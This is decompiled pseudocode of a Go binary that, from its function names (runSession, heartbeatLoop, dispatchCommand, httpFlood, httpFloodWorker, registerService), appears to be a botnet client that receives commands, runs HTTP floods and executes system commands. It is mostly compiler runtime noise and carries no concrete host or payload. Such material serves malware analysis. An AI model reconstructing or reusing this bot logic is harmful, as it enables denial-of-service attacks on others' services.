SundayMondayFridayAugustminutesecondSHA-NIavx512popcntrdrandrdseedsecret into numberbrotlipsk_kecookiesha256sha512uint16uint32uint64chan<-<-chan ValueAcceptServerexpectCommonsocks5AES-NIrdtscp\\.//^\\STREEThangupkilledallow"
  ;
  key_02.str = (uint8 *)((long)&DAT_00736010 + 5);
  runtime_mapassign_faststr((internal_abi_MapType *)&DAT_00000004,m,key_02,in_R8);
  extraout_RAX_05[1] = 2;
  puVar2 = extraout_RAX_05;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier1();
    *in_R11 = extraout_RDX_03;
    puVar2 = extraout_RAX_06;
  }
  *puVar2 = 0x736017;
  key_03.len = (int)&DAT_007360e2;
  key_03.str = (uint8 *)((long)&DAT_00736010 + 7);
  runtime_mapassign_faststr((internal_abi_MapType *)0x3,m,key_03,in_R8);
  extraout_RAX_07[1] = 2;
  puVar2 = extraout_RAX_07;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier1();
    *in_R11 = extraout_RDX_04;
    puVar2 = extraout_RAX_08;
  }
  *puVar2 = &DAT_00736019;
  key_04.len = (int)
               "WARNEXEC%08xSTAT12.1Edge16.011.011.1ALPS1080Host&lt;&gt;idlePOSTEtagDatetrueicmpigmp \r\t\nftpshttppop3smtp) = dialreadfile on bindunixwaitopenstatsynclinkPWD=PATHallgallprootitabsbrkdead is LEAFheapbase at Has used of  <==GOGC] = s + ,r2= pc=: p=cas1cas2cas3cas4cas5cas6\n\tm= sp= sp: lr: fp= gp= mp=bad\n) m=AtoiJuneJuly as hour in /etcsha1AVX2avx2bmi1bmi2cx16ermssse3sse2boolcertzlibzstdocspX509NULLnull \t\r\nint8uintchanfunccallkind != FromhostdateX4_2xn--fsrmasn1quit3125bitsNameTypeetagfromvary,#=:linuxamd64pkillstarttls: Early%s-%sh2-16h2-15h2-14parse&amp;&#34;&#39;https%s %qclosesocks<nil>ECDSA%s@%sfalseErrorfilesimap2imap3imapspop3shostswritechdirlstatgetwdpipe2defersweeptestRtestWexecWhchanexecRschedsudogtimergscanmheaptracepanicsleepslicegcing MB,  got= ...\n objs max=scav  ptr ] = (trap:init  ms, fault and  tab= tag= top=[...], fp:MarchAprilmonthLocalSHA-1P-224P-256P-384P-521sse41sse42ssse3 via array (at int16int32int64uint8utf-8%s*%d:pathGreek1562578125ClassrangestraceltraceenablerebootGolangChrome115_PQ120_PQSafariX25519%w%.0w%w: %sspdy/3spdy/2 bytesunusedactiveclosedCookiePragmasocks tlskexlengthkem_idML-DSA%s: %s, not StringFormat[]bytestringnetdnsdomaingophertelnetlisten.onionip+netsocketspliceacceptwaitidexec: sysmontimersefenceselectleakedstructGOROOTobject       next= jobs= goid sweep  B -> % util alloc free  span= prev= list=, i =  code= addr=], sp= m->p= p->m=SCHED  curg= ctxt: min=  max= bad ts(...)\n m=nil base SundayMondayFridayAugustminutesecondSHA-NIavx512popcntrdrandrdseedsecret into numberbrotlipsk_kecookiesha256sha512uint16uint32uint64chan<-<-chan ValueAcceptServerexpectCommonsocks5AES-NIrdtscp\\.//^\\STREEThangupkilledallow"
  ;
  key_04.str = &DAT_00736019;
  runtime_mapassign_faststr((internal_abi_MapType *)&DAT_00000004,m,key_04,in_R8);
  extraout_RAX_09[1] = 2;
  puVar2 = extraout_RAX_09;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier1();
    *in_R11 = extraout_RDX_05;
    puVar2 = extraout_RAX_10;
  }
  *puVar2 = &DAT_0073601b;
  key_05.len = (int)&DAT_007360eb;
  key_05.str = &DAT_0073601b;
  runtime_mapassign_faststr((internal_abi_MapType *)0x3,m,key_05,in_R8);
  extraout_RAX_11[1] = 2;
  puVar2 = extraout_RAX_11;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier1();
    *in_R11 = extraout_RDX_06;
    puVar2 = extraout_RAX_12;
  }
  *puVar2 = &DAT_0073601d;
  key_06.len = iStack0000000000000008;
  key_06.str = &DAT_0073601d;
  runtime_mapaccess1_faststr(piStack0000000000000010,m,key_06,in_R8);
  time_Now((time_Time)in_stack_fffffffffffffe28);
  layout.len = 0x13;
  layout.str = &DAT_0073ab58;
  iVar4 = 0x13;
  puVar5 = &DAT_0073ab58;
  ~r0.len = iStack0000000000000008;
  ~r0.str = extraout_RDX_07;
  time_Time_Format((time_Time)in_stack_fffffffffffffe28,layout,~r0);
  val.len = iVar4;
  val.str = puVar5;
  runtime_convTstring(val,&DAT_0073601f);
  local_180[0] = &DAT_00a493a8;
  val_00.len = iVar4;
  val_00.str = puVar5;
  runtime_convTstring(val_00,&DAT_00a493a8);
  local_170 = &DAT_00a493a8;
  val_01.len = iVar4;
  val_01.str = puVar5;
  runtime_convTstring(val_01,&DAT_00a493a8);
  local_160 = &DAT_00a493a8;
  val_02.len = iVar4;
  val_02.str = puVar5;
  runtime_convTstring(val_02,&DAT_00a493a8);
  local_150 = &DAT_00a493a8;
  w.data = local_180;
  w.tab = (internal_abi_ITab *)&DAT_00000016;
  format.len = (int)&DAT_0073bf80;
  format.str = (uint8 *)&DAT_00a493a8;
  fmt_Fprintf(w,format,in_stack_fffffffffffffe28,4,in_stack_fffffffffffffe40);
  return;
}

// ---- main.runSession.gowrap2 @ 006c4260 ----
void main_runSession_gowrap2(void)

{
  void *in_RSI;
  internal_abi_ITab *in_RDI;
  long unaff_R14;
  net_Conn c;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack();
  }
  c.data = in_RSI;
  c.tab = in_RDI;
  main_heartbeatLoop(c);
  return;
}

// ---- main.heartbeatLoop.deferwrap1 @ 006c42a0 ----
void main_heartbeatLoop_deferwrap1(void)

{
  long in_RDX;
  long extraout_RDX;
  undefined1 in_SIL;
  runtime_timeTimer *in_RDI;
  long unaff_R14;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack();
    in_RDX = extraout_RDX;
  }
  if (*(char *)(*(long *)(in_RDX + 8) + 8) != '\0') {
    time_stopTimer(in_RDI,(bool)in_SIL);
  }
  return;
}

// ---- main.dispatchCommand.gowrap1 @ 006c42e0 ----
void main_dispatchCommand_gowrap1(void)

{
  uint8 *in_RDX;
  uint8 *extraout_RDX;
  long unaff_R14;
  string host;
  int in_stack_ffffffffffffffc0;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack();
    in_RDX = extraout_RDX;
  }
  host.len = *(int *)(in_RDX + 0x18);
  host.str = in_RDX;
  main_executeMethod(*(string *)(in_RDX + 0x20),host,*(string *)(in_RDX + 0x30),
                     in_stack_ffffffffffffffc0);
  return;
}

// ---- main.httpFlood.func1 @ 006c4320 ----
void main_httpFlood_func1(void)

{
  long in_RDX;
  long extraout_RDX;
  long unaff_R14;
  string port;
  code *local_20;
  int local_18;
  code **local_10;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack();
    in_RDX = extraout_RDX;
  }
  local_18 = *(int *)(in_RDX + 8);
  local_20 = main_httpFlood_func1_deferwrap1;
  local_10 = &local_20;
  port.len = *(int *)(in_RDX + 0x20);
  port.str = (uint8 *)local_10;
  main_httpFloodWorker(*(string *)(in_RDX + 0x28),port,local_18);
  (**local_10)();
  return;
}

// ---- main.httpFlood.func1.deferwrap1 @ 006c43a0 ----
void main_httpFlood_func1_deferwrap1(void)

{
  long in_RDX;
  long extraout_RDX;
  long unaff_R14;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack();
    in_RDX = extraout_RDX;
  }
  sync___WaitGroup__Add(*(sync_WaitGroup **)(in_RDX + 8),-1);
  return;
}

// ---- main.dispatchCommand.func1 @ 006c43e0 ----
void main_dispatchCommand_func1(void)

{
  os_exec_Cmd *~r0;
  void *extraout_RDX;
  os_exec_Cmd *poVar1;
  os_exec_Cmd *c;
  long unaff_R14;
  error ~r0_00;
  __string in_stack_ffffffffffffffd0;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
  }
  main_registerService();
  poVar1 = (os_exec_Cmd *)0x0;
  c = poVar1;
  os_exec_Command((string)ZEXT816(0),in_stack_ffffffffffffffd0,~r0);
  ~r0_00.data = extraout_RDX;
  ~r0_00.tab = (internal_abi_ITab *)poVar1;
  os_exec___Cmd__Run(c,~r0_00);
  return;
}

// ---- main.runSession.deferwrap1 @ 006c4420 ----
void main_runSession_deferwrap1(void)

{
  uint8 *in_RDX;
  uint8 *extraout_RDX;
  int in_RSI;
  long unaff_R14;
  string tag;
  string msg;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    in_RDX = extraout_RDX;
  }
  tag.len = in_RSI;
  tag.str = &DAT_0000000e;
  msg.len = (int)
            "session closedbad record MACinternal errorX25519MLKEM768Content-Lengthunknown error unknown code: /etc/ssl/certsx509sha256skid/etc/protocolsunknown mode:  (core dumped)userArenaStateGC (dedicated)read mem statsupdatemaxprocsgcstoptheworldprofstackdepthtraceallocfreeGC assist waitfinalizer waitsync.Cond.WaitSIGABRT: aborts.allocCount= Value of type runtime: mmap(nil elem type! to finalizer  finalizers + GC worker initruntime: full=runtime: want=scan: class L MB; allocated allspans arrayscavenge indexno deferreturnbad restart PC, called from\n-thread limit\nstopm spinningruntime: p id  nmidlelocked= needspinning= schedticks=[ randinit twicestore64 failedsemaRoot queuebad allocCountbad span statestack overflow untyped args  out of range no module data in goroutine runtime: goid=invalid syntax: extra text: zero parameterunexpected EOF.WithDeadline(Raw Public Keyexplicit_primeexplicit_char2BLOCK_LENGTH_2BLOCK_LENGTH_1unknown dsbyteunsafe.Pointer on zero Valueunknown methodAccept-CharsetDkim-Signaturecontent-lengthREQUEST_METHODMLKEM1024-P384data truncatedno such deviceis a directorytext file busyfile too largetoo many linkslevel 3 haltedlevel 2 haltedprotocol errortoo many userswindow changed1907348632812595367431640625RCodeNameErrorResourceHeaderunreachable:  malformed filesyscall failedcrypto/fips140mime/multipartasynctimerchansurrogate pairunknown optionaccept-charsetdial %s (%d/%d)dial failed: %vrecord overflowbad certificatePKCS1WithSHA256PKCS1WithSHA384PKCS1WithSHA512ClientAuthType(unknown versionclient finishedserver finishedurlstrictcolonsunexpected typebad trailer keyAccept-Encodingtlsdemote256eccextensions typeextensions datax509usepolicieskeyEnciphermentmissing addressunknown networknot a directorycopy_file_rangecomputeMaxProcsupdateMaxProcsGallocmRInternalGC (fractional)write heap dumpasyncpreemptoffcheckfinalizerstracebacklabelsforce gc (idle)sync.Mutex.Lockruntime.Goschedmalloc deadlockruntime error: scan missed a gmisaligned maskruntime: min = runtime: inUse=runtime: max = requested skip=bad panic stackre..." /* TRUNCATED STRING LITERAL */
  ;
  msg.str = in_RDX;
  main_writeLog(tag,msg);
  return;
}

// ---- go:textfipsstart @ 006c4460 ----

void go_textfipsstart(void)

{
  code *pcVar1;
  
  pcVar1 = (code *)swi(3);
  (*pcVar1)();
  return;
}

// ---- crypto/internal/fips140.fatal @ 006c4480 ----

void crypto_internal_fips140_fatal(string s)

{
  int iVar1;
  uint8 *puVar2;
  long unaff_R14;
  string s_00;
  
  iVar1 = s.len;
  puVar2 = s.str;
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
  }
  s_00.len = iVar1;
  s_00.str = puVar2;
  runtime_fatal(s_00);
  return;
}

// ---- crypto/internal/fips140.getIndicator @ 006c44c0 ----

void crypto_internal_fips140_getIndicator(uint8 ~r0)

{
  return;
}

// ---- crypto/internal/fips140.setIndicator @ 006c44e0 ----
void crypto_internal_fips140_setIndicator(uint8 indicator)

{
  long unaff_R14;
  
  *(uint8 *)(unaff_R14 + 0xd8) = indicator;
  return;
}

// ---- crypto/internal/fips140/v1%2e26%2e0-cd900eea.init @ 006c4500 ----

int crypto_internal_fips140_v1_2e26_2e0_cd900eea_init(EVP_PKEY_CTX *ctx)

{
  uint8 *extraout_RAX;
  uint8 *extraout_RAX_00;
  uint8 *puVar1;
  int in_RCX;
  uint8 *in_RDX;
  uint8 *extraout_RDX;
  int in_RSI;
  undefined8 *in_R11;
  long unaff_R14;
  string name;
  string ~r0;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    in_RDX = extraout_RDX;
  }
  name.len = in_RSI;
  name.str = (uint8 *)ctx;
  ~r0.len = in_RCX;
  ~r0.str = in_RDX;
  crypto_internal_fips140deps_godebug_Value(name,~r0);
  crypto_internal_fips140_v1_2e26_2e0_cd900eea_failfipscast.len = 0xd;
  puVar1 = extraout_RAX;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier2();
    *in_R11 = extraout_RAX_00;
    in_R11[1] = crypto_internal_fips140_v1_2e26_2e0_cd900eea_failfipscast.str;
    puVar1 = extraout_RAX_00;
  }
  crypto_internal_fips140_v1_2e26_2e0_cd900eea_failfipscast.str = puVar1;
  return (int)puVar1;
}
